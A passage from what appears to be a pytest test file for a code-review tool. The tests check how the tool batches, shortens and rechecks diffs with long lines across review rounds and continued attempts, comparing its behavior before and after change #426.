    its n-th turn left answer, in process, what the n-th of `answers` returns. With `shorten` false
    nothing is left out of any line, as before #426. Returns the exit code, review and status of
    each step, its results, and the reviewers' packets by the writer's turn: sorted, as several
    batches are sent at once, and `steady`."""
    ends, results, packets = [], [], {}

    def answer(packet):
        turn = sum(call["role"] == "writer" for call in calls(h))
        packets.setdefault(turn, []).append(packet)
        return answers[turn - 1]()

    with monkeypatch.context() as patch:
        if not shorten:
            patch.setattr(capture, "_shorten", lambda chunk: (chunk, 0))
        patch.setenv("FAKE_STATE", str(h["calls"]))
        patch.setenv("FAKE_SCENARIO", "rounds")
        patch.setenv("FAKE_ROUNDS", str(rounds))
        reviewers_in_process(patch, answer)
        for flags in steps:
            code = h["run"](*flags)
            results.append(h["result"]())
            ends.append((code, results[-1]["review"], results[-1]["status"]))
    return ends, results, {turn: sorted(map(steady, sent)) for turn, sent in packets.items()}


def now_and_before(h, monkeypatch, tmp_path, turns, answers, *steps):
    """`attempts` whose writer leaves the files of each of `turns`: on the task of `h` and, as
    before #426, on the same request in a copy of its repository as it is now."""
    for turn, files in enumerate(turns, 1):
        write_round(tmp_path, files, turn)
    root = tmp_path / "before" / "repo"
    shutil.copytree(h["repo"], root)
    store = Store(root)
    task = store.create(REQUEST)
    argv = ["run", task, "--repository", str(root), "--executable", str(h["fake"]), "--foreground"]
    copy = dict(
        repo=root,
        calls=tmp_path / "before" / "calls.json",
        run=lambda *flags: cli.main([*argv, *flags]),
        result=lambda: json.loads(store.get(task)["result"]),
    )
    rounds = tmp_path / "rounds"
    return (
        attempts(h, monkeypatch, rounds, answers, *steps),
        attempts(copy, monkeypatch, rounds, answers, *steps, shorten=False),
    )


def test_a_continued_attempt_after_such_lines_reviews_again_a_change_that_now_fits(
    harness,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    root = harness["repo"]
    before, after = pages(5)
    back = {name: before[name] for name in list(before)[3:]}
    commit(root, before)
    turns = (
        after | {"calc.py": MODULE % "min(x, 10)", "test_page.py": CHECK},
        back | {"calc.py": MODULE % "x if x < 10 else 10"},
    )
    steps = (("--rounds", "1"), ("--continue",))
    (ends, (first, result), packets), (was, (cut_first, _), earlier) = now_and_before(
        harness, monkeypatch, tmp_path, turns, (finds, says), *steps
    )
    # the first attempt's review was whole only without the unchanged text of its long lines
    (packet,) = packets[1]
    assert all(by_its_edit(line) in packet for line in after.values())
    assert "review_partial" not in codes(first)
    assert long_line_notes(first) == [long_lines_note("diff", **dict.fromkeys(after, 2))]
    # before #426 it was cut, and an attempt continued from it reviewed the whole change, with
    # no correction to show. So does this one, of a change its packets now hold as git wrote it:
    # its reviewers get the packets they got then, with the same context under the same batch
    assert "review_partial" in codes(cut_first) and len(earlier[1]) == 4
    assert packets[2] == earlier[2]
    whole, complete = as_git_wrote_it(monkeypatch, root, result["base"], result["commit"])
    assert complete and len(whole) == len(packets[2]) == 3
    assert all(sum(text in packet for packet in packets[2]) == 1 for _, text in whole)
    assert "[line shortened" not in "".join(packets[2])
    assert not any("## The correction" in packet for packet in packets[2])
    assert all(FOUND["problem"] in packet for packet in packets[2])
    assert ends == was == [OPEN, APPROVED]
    (stage,) = stages(result)
    assert not stage["recheck"] and "correction_chars" not in stage
    assert not {"review_long_lines", "review_partial"} & codes(result)


@pytest.mark.parametrize("lost", [no_verdict, fails])
def test_a_third_attempt_reviews_the_whole_change_when_the_second_had_no_verdict_on_it(
    harness,  # noqa: F811
    monkeypatch,
    tmp_path,
    lost,
):
    root = harness["repo"]
    before, after = pages(5)
    commit(root, before)
    turns = (
        after | {"calc.py": MODULE % "min(x, 10)", "test_page.py": CHECK},
        before | {"calc.py": MODULE % "min(10, x)", "test_page.py": FAILING},
        {"test_page.py": CHECK},
    )
    steps = (("--rounds", "1"), ("--continue",), ("--continue",))
    (ends, (first, second, third), packets), (was, (cut_first, *_), earlier) = now_and_before(
        harness, monkeypatch, tmp_path, turns, (finds, lost, says), *steps
    )
    # the first attempt's review was cut before #426, and is whole now for what is left out
    assert "review_partial" in codes(cut_first) and "review_partial" not in codes(first)
    assert long_line_notes(first) == [long_lines_note("diff", **dict.fromkeys(after, 2))]
    # the second attempt puts the pages back, so its reviewer gets the whole change as git wrote
    # it, as before #426: a reply without a verdict is asked for once more, a failure is not
    assert packets[2] == earlier[2] and len(packets[2]) == (2 if lost is no_verdict else 1)
    assert "## The correction" not in packets[2][0] and second["tests"]["passed"] is False
    assert ("reviewer_failed" in codes(second)) == (lost is fails)
    # no review with a verdict has shown this change since the one that was cut before #426:
    # then the third attempt had no reviewed capture to start from, and now it gives up the first
    # attempt's. Its reviewer gets all of the change, and no correction since the long lines
    assert packets[3] == earlier[3]
    (packet,) = packets[3]
    ((paths, whole),), complete = as_git_wrote_it(monkeypatch, root, third["base"], third["commit"])
    assert complete and paths == ["calc.py", "test_page.py"] and whole in packet
    assert "## The correction" not in packet and "[line shortened" not in packet
    assert ends == was == [OPEN, (2, None, "needs_attention"), APPROVED]
    (stage,) = stages(third)
    assert not stage["recheck"] and "correction_chars" not in stage
    assert not {"review_long_lines", "review_partial"} & codes(third)


def test_a_review_of_the_change_without_a_verdict_keeps_the_capture_reviewed_in_the_same_run(
    harness,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    before, after = pages(5)
    last = list(before)[-1]
    commit(harness["repo"], before)
    turns = (
        after | {"calc.py": MODULE % "min(x, 10)", "test_page.py": CHECK},
        {last: before[last], "calc.py": MODULE % "min(10, x)", "test_page.py": FAILING},
        {"calc.py": MODULE % "x if x < 10 else 10", "test_page.py": CHECK},
    )
    (ends, (result,), packets), (was, _, earlier) = now_and_before(
        harness, monkeypatch, tmp_path, turns, (finds, no_verdict, says), ("--rounds", "3")
    )
    # the second review is of the change as git wrote it, in four batches now that one page is
    # back, and of the correction: none of its reviewers gives a verdict, asked twice
    assert packets[2] == earlier[2] and len(packets[2]) == 8
    # a run had its reviewed capture before #426 too, and keeps it: the third review shows the
    # change again, as after any review with a batch that was not reviewed, and under each batch
    # all that was corrected since the first review
    assert packets[3] == earlier[3] and len(packets[3]) == 4
    undone = f"\n-{after[last]}+{before[last]}"
    for packet in packets[3]:
        assert "## Diff (batch " in packet and undone in correction(packet)
        assert "\n-    return min(x, 10)\n+    return x if x < 10 else 10\n" in correction(packet)
    assert ends == was == [APPROVED] and result["rounds"] == 3


def test_a_recheck_after_a_whole_review_that_followed_such_lines_is_of_the_correction_alone(
    harness,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    before, after = pages(5)
    commit(harness["repo"], before)
    turns = (
        after | {"calc.py": MODULE % "min(x, 10)", "test_page.py": FAILING},
        before | {"calc.py": MODULE % "min(10, x)", "test_page.py": CHECK},
        {"calc.py": MODULE % "x if x < 10 else 10"},
    )
    (ends, (result,), packets), (was, (earlier_result,), earlier) = now_and_before(
        harness, monkeypatch, tmp_path, turns, (no_verdict, finds, says), ("--rounds", "3")
    )
    one, two, three = stages(result)
    # the first review, of lines without their unchanged text, has no verdict, and a test fails
    assert one["diff_long_lines"] == dict.fromkeys(after, 2) and one["verdict"] is None
    assert "review_partial" in codes(earlier_result) and len(earlier[1]) == 8
    # the second is of the whole change, which fits as git wrote it once the pages are back, and
    # the third of the correction since that one alone: both as before #426
    assert packets[2] == earlier[2] and packets[3] == earlier[3]
    (whole,), (recheck,) = packets[2], packets[3]
    assert "## The correction" not in whole and "\n+    return min(10, x)\n" in whole
    assert "## Diff" not in recheck
    assert "\n-    return min(10, x)\n+    return x if x < 10 else 10\n" in correction(recheck)
    assert not two["recheck"] and three["recheck"] and "diff_chars" not in three
    assert ends == was == [APPROVED] and result["rounds"] == 3
    assert long_line_notes(result) == [long_lines_note("diff", **dict.fromkeys(after, 2))]


@pytest.mark.parametrize("steps", [[("--rounds", "3")], [("--rounds", "2"), ("--continue",)]])
def test_a_change_that_fits_is_reviewed_again_after_a_correction_without_its_unchanged_text(
    harness,  # noqa: F811
    monkeypatch,
    tmp_path,
    steps,
):
    root = harness["repo"]
    before, after = pages(5)
    back = {name: before[name] for name in list(before)[2:]}
    commit(root, before)
    turns = (
        {"calc.py": MODULE % "min(x, 10)", "test_page.py": CHECK},
        after | {"calc.py": MODULE % "min(10, x)"},
        back | {"calc.py": MODULE % "x if x < 10 else 10"},
    )
    (ends, results, packets), (was, earlier_results, earlier) = now_and_before(
        harness, monkeypatch, tmp_path, turns, (finds, finds, says), *steps
    )
    # the correction that edits the pages was cut before #426, and is whole now in one packet
    # without the unchanged text of its lines
    recheck = stages(results[0])[1]
    assert recheck["recheck"] and recheck["correction_long_lines"] == dict.fromkeys(after, 2)
    assert recheck["correction_truncated"] == 0 and len(packets[2]) == 1
    assert stages(earlier_results[0])[1]["correction_omitted"] == 1 and len(earlier[2]) == 4
    assert all(by_its_edit(line) in correction(packets[2][0]) for line in after.values())
    # so before #426 the next review was given the whole change again. It still is, now that
    # three pages are back and the packets hold the rest as git wrote it: the same packets
    result = results[-1]
    assert packets[3] == earlier[3] and "[line shortened" not in "".join(packets[3])
    whole, complete = as_git_wrote_it(monkeypatch, root, result["base"], result["commit"])
    assert complete and [paths for paths, _ in whole] == [
        ["calc.py", "page0.html"],
        ["page1.html", "test_page.py"],
    ]
    assert all(sum(text in packet for packet in packets[3]) == 1 for _, text in whole)
    undone = [f"\n-{after[name]}+{before[name]}" for name in back]
    if len(steps) == 1:
        # in the same run under each batch of the change a batch of the correction, in turn
        shown = [[text in correction(packet) for text in undone] for packet in packets[3]]
        assert sorted(shown) == [[False, False, True], [False, True, False], [True, False, False]]
    else:
        # and in a continued attempt, which had no reviewed capture then, with no correction
        assert len(packets[3]) == 2
        assert not any("## The correction" in packet for packet in packets[3])
    (stage,) = stages(result)[-1:]
    assert not stage["recheck"] and (stage["diff_truncated"], stage["diff_omitted"]) == (0, 0)
    assert ends == was == ([APPROVED] if len(steps) == 1 else [OPEN, APPROVED])
    assert "review_partial" not in codes(result)


def test_a_change_that_is_cut_as_git_wrote_it_stays_a_recheck_of_the_correction(
    harness,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    before, after = pages(1)
    (name,) = before
    commit(harness["repo"], before)
    modules = tables(**dict.fromkeys(("m0", "m1", "m2", "m3"), 1700))
    for turn, files in enumerate(
        (
            modules | after | {"calc.py": MODULE % "min(x, 10)", "test_page.py": CHECK},
            before | tables(m4=1700) | {"calc.py": MODULE % "x if x < 10 else 10"},
        ),
        1,
    ):
        write_round(tmp_path, files, turn)
    ends, (result,), packets = attempts(
        harness, monkeypatch, tmp_path / "rounds", (finds, says), ("--rounds", "2")
    )
    first, recheck = stages(result)
    # four modules that each take a packet and the page: whole, without unchanged text of its line
    assert first["batches"] == 4 and (first["diff_truncated"], first["diff_omitted"]) == (0, 0)
    assert first["diff_long_lines"] == {name: 2}
    # the correction puts the page back and adds a module: as git wrote it the change has no long
    # line left, and is more than the packets hold. That is no change its reviewers get whole, so
    # they get the correction alone, as after any whole review, and the run can end approved
    base, head = result["base"], result["commit"]
    whole, complete = as_git_wrote_it(monkeypatch, harness["repo"], base, head)
    assert not complete and capture.review_diff_batches(harness["repo"], base, head) == (
        whole,
        complete,
    )
    assert len(packets[2]) == 2 and not any("## Diff" in packet for packet in packets[2])
    shown = "".join(correction(packet) for packet in packets[2])
    assert f"\n-{after[name]}+{before[name]}" in shown and '+    ("m4-row-1699", 1699),\n' in shown
    assert recheck["recheck"] and "diff_chars" not in recheck
    assert (recheck["correction_truncated"], recheck["correction_omitted"]) == (0, 0)
    assert ends == [APPROVED] and "review_partial" not in codes(result)
    assert long_line_notes(result) == [long_lines_note("diff", **{name: 2})]


def test_a_third_attempt_rechecks_the_correction_after_a_verdict_on_the_whole_change(
    harness,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    before, after = pages(5)
    commit(harness["repo"], before)
    turns = (
        after | {"calc.py": MODULE % "min(x, 10)", "test_page.py": CHECK},
        before | {"calc.py": MODULE % "min(10, x)"},
        {"calc.py": MODULE % "x if x < 10 else 10"},
    )
    steps = (("--rounds", "1"), ("--continue",), ("--continue",))
    (ends, (first, _, third), packets), (was, (cut_first, *_), earlier) = now_and_before(
        harness, monkeypatch, tmp_path, turns, (finds, finds, says), *steps
    )
    # the first attempt's review was cut before #426, and is whole now for what is left out
    assert "review_partial" in codes(cut_first) and "review_partial" not in codes(first)
    # the second attempt puts the pages back: its reviewer gets the whole change as git wrote it
    # and no correction, as before #426, and asks for a change
    assert packets[2] == earlier[2] and len(packets[2]) == 1
    assert "## Diff" in packets[2][0] and "## The correction" not in packets[2][0]
    # that verdict is on the whole change, so its capture is the reviewed one, then and now: the
    # third attempt's reviewer gets what was corrected since, alone
    assert packets[3] == earlier[3]
    (packet,) = packets[3]
    assert "## Diff" not in packet
    assert "\n-    return min(10, x)\n+    return x if x < 10 else 10\n" in correction(packet)
    assert ends == was == [OPEN, OPEN, APPROVED]
    (stage,) = stages(third)
    assert stage["recheck"] and "diff_chars" not in stage
    assert not {"review_long_lines", "review_partial"} & codes(third)


def test_a_continued_attempt_on_a_change_with_no_long_line_rechecks_the_correction_as_before(
    harness,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    turns = (
        {"calc.py": MODULE % "min(x, 10)", "test_page.py": CHECK},
        {"calc.py": MODULE % "x if x < 10 else 10"},
    )
    steps = (("--rounds", "1"), ("--continue",))
    (ends, (first, result), packets), (was, _, earlier) = now_and_before(
        harness, monkeypatch, tmp_path, turns, (finds, says), *steps
    )
    # nothing was left out of any line of the first review, and its result says so
    assert packets[1] == earlier[1] and "[line shortened" not in packets[1][0]
    assert first["review_shortened"] is False and long_line_notes(first) == []
    # so the attempt continued from it is what it was before #426: of the correction alone
    assert packets[2] == earlier[2]
    (packet,) = packets[2]
    assert "## Diff" not in packet
    assert "\n-    return min(x, 10)\n+    return x if x < 10 else 10\n" in correction(packet)
    assert ends == was == [OPEN, APPROVED]
    (stage,) = stages(result)
    assert stage["recheck"] and "diff_chars" not in stage
    assert result["review_shortened"] is False and long_line_notes(result) == []


@pytest.mark.parametrize("lost", [no_verdict, fails])
@pytest.mark.parametrize("steps", [[("--rounds", "3")], [("--rounds", "2"), ("--continue",)]])
def test_a_change_shown_whole_only_to_a_reviewer_without_a_verdict_is_reviewed_again(
    harness,  # noqa: F811
    monkeypatch,
    tmp_path,
    lost,
    steps,
):
    start, end = numbered(50_000, ","), numbered(50_000, ";")
    commit(harness["repo"], {"page.html": f"{start}<i>x</i>{end}\n"})

    def table(first):
        rows = "".join(f'    ("big-row-{i}", {i}),\n' for i in range(first, 2600))
        return {"big.py": f"ROWS = [\n{rows}]\n"}

    last = '\n+    ("big-row-2599", 2599),\n'
    turns = (
        table(0)
        | {"page.html": f"{start}<b>x</b>{end}\n"}
        | {"calc.py": MODULE % "min(x, 10)", "test_page.py": CHECK},
        table(800) | {"calc.py": MODULE % "min(10, x)", "test_page.py": FAILING},
        {"test_page.py": CHECK},
    )
    for turn, files in enumerate(turns, 1):
        write_round(tmp_path, files, turn)
    ends, results, packets = attempts(
        harness, monkeypatch, tmp_path / "rounds", (finds, lost, says), *steps
    )
    one, two = stages(results[0])[:2]
    three = stages(results[-1])[-1]
    # the table is more than a packet holds, also without the unchanged text of the page's line:
    # the first review is cut, and its verdict is on a change whose last rows no packet shows
    assert one["diff_truncated"] == 1 and one["verdict"] == "REQUEST_CHANGES"
    assert not any(last in packet for packet in packets[1])
    # with 800 rows fewer the change is whole in one packet, only for what is left out of the
    # page's line: before #426 this review was cut too. Its reviewer has the last rows, and gives
    # no verdict on them
    assert two["diff_long_lines"] == {"page.html": 2} and two["verdict"] is None
    assert (two["diff_truncated"], two["diff_omitted"]) == (0, 0)
    assert all(last in packet for packet in packets[2])
    # so no review with a verdict has shown those rows, and the next one is given the change
    # again, as after a review that was cut: not what was corrected since the first one alone
    (packet,) = packets[3]
    assert "## Diff" in packet and last in packet.split("## The correction")[0]
    assert not three["recheck"] and three["verdict"] == "APPROVE"
    assert three["diff_long_lines"] == {"page.html": 2}
    assert (three["diff_truncated"], three["diff_omitted"]) == (0, 0)
    # all of the change is in that packet, so the run can end approved
    assert ends == ([APPROVED] if len(steps) == 1 else [(2, None, "needs_attention"), APPROVED])
